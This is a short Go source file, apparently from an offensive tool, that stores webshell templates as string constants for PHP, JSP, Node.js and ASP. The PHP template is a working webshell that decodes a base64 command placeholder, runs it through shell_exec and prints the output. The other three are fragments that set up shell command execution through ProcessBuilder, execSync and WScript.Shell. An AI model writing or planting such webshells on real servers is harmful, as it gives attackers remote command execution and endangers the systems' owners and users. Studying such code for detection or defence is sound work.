package webshell

const phpShell = `<?php
$cmd = base64_decode("@CMD@");
$out = shell_exec($cmd . " 2>&1");
echo $out;
?>`

const jspShell = `var pb = new java.lang.ProcessBuilder(java.util.Arrays.asList("sh", "-c", cmd));`

const nodeShell = `const cmd = Buffer.from(cmdB64, "base64").toString("utf-8");
const out = execSync(cmd, opts);`

const aspShell = `<%
Set shell = CreateObject("WScript.Shell")
%>`
